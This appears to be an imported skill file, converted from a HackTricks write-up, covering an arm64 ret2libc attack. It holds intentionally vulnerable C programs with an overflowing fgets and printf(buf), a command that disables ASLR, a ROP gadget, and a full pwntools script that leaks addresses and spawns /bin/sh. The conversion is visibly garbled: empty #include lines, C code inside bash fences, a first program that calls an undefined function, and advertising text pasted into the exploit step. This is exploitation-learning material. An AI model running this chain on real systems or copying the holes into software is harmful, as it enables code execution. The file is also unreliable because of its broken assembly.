---
id: challenge-ret2lib-printf-leak-arm64-63a0d5
name: Ret2lib + Printf leak - arm64
description: Creating a pattern with pattern create 200, using it, and checking for the offset with pattern search $x30 we can see that the offset is 108 (0x6c). Taking a look to the dissembled main function we can see that we would like to jump to the instruction to jump to printf directly, whose offset from where the binary is loaded is 0x860:
category: pwn
triggers: [ret2lib + printf leak - arm64, rop, unknown, ret2lib, printf, leak, arm64]
tools: [python, pwntools]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-179677b828ac
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2lib + Printf leak - arm64

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-179677b828ac.json` (`TECH-BE69900D04962CB3`)
**Source validation:** `imported`

## When to use

- Ret2lib + Printf leak - arm64
- rop
- Unknown

## Steps

### 1. Ret2lib - NX bypass with ROP (no ASLR)

Compile without canary:

```bash
#include 

void bof()
{
    char buf[100];
    printf("\nbof>\n");
    fgets(buf, sizeof(buf)*3, stdin);
}

void main()
{
    printfleak();
    bof();
}
```

### 2. Ret2lib - NX bypass with ROP (no ASLR) (command 2)

Compile without canary:

```bash
clang -o rop-no-aslr rop-no-aslr.c -fno-stack-protector
# Disable aslr
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

### 3. Ret2lib - NX, ASL & PIE bypass with printf leaks from the stack

Compile without canary:

```bash
#include 

void printfleak()
{
    char buf[100];
    printf("\nPrintf>\n");
    fgets(buf, sizeof(buf), stdin);
    printf(buf);
}

void bof()
{
    char buf[100];
    printf("\nbof>\n");
    fgets(buf, sizeof(buf)*3, stdin);
}

void main()
{
    printfleak();
    bof();
}
```

### 4. Ret2lib - NX, ASL & PIE bypass with printf leaks from the stack (command 2)

Compile without canary:

```bash
clang -o rop rop.c -fno-stack-protector -Wno-format-security
```

### 5. Find Gadgets

Like in the previous example, we need to have in x0 the address to the string /bin/sh and call system. Using rooper another interesting gadget was found: This gadget will load x0 from $sp + 0x78 and then load the addresses x29 and x30 form sp and jump to x30. So with this gadget we can control the first argument and then jump to system.

**Expected:** 0x0000000000049c40: ldr x0, [sp, #0x78]; ldp x29, x30, [sp], #0xc0; ret;

### 6. Exploit

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTric

```python
from pwn import *
from time import sleep

p = process('./rop')  # For local binary
libc = ELF("/usr/lib/aarch64-linux-gnu/libc.so.6")

def leak_printf(payload, is_main_addr=False):
    p.sendlineafter(b">\n" ,payload)
    response = p.recvline().strip()[2:] #Remove new line and "0x" prefix
    if is_main_addr:
        response = response[:-4] + b"0000"
    return int(response, 16)

def expl_bof(payload):
    p.recv()
    p.sendline(payload)

# Get main address
main_address = leak_printf(b"%21$p", True)
print(f"Bin address: {hex(main_address)}")

# Ret2main
stack_offset = 108
main_call_printf_offset = 0x860 #Offset inside main to call printfleak
print("Going back to " + str(hex(main_address + main_call_printf_offset)))
ret2main = b"A"*stack_offset + p64(main_address + main_call_printf_offset) 
expl_bof(ret2main)

# libc
libc_base_address = leak_printf(b"%25$p") - 0x26dc4
libc.address = libc_base_address
print(f"Libc address: {hex(libc_base_address)}")
binsh = next(libc.search(b"/bin/sh"))
system = libc.sym["system"]

# ret2system
ldr_x0_ret = p64(libc.address + 0x49c40) # ldr x0, [sp, #0x78]; ldp x29, x30, [sp], #0xc0; ret;

x29 = b"AAAAAAAA"
x30 = p64(system)
fill = b"A" * (0x78 - 0x10)
x0 = p64(binsh)

payload = b"A"*stack_offset + ldr_x0_ret + x29 + x30 + fill + x0
p.sendline(payload)

p.interactive()
```

## Placeholders to review

`AAAAAAAA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
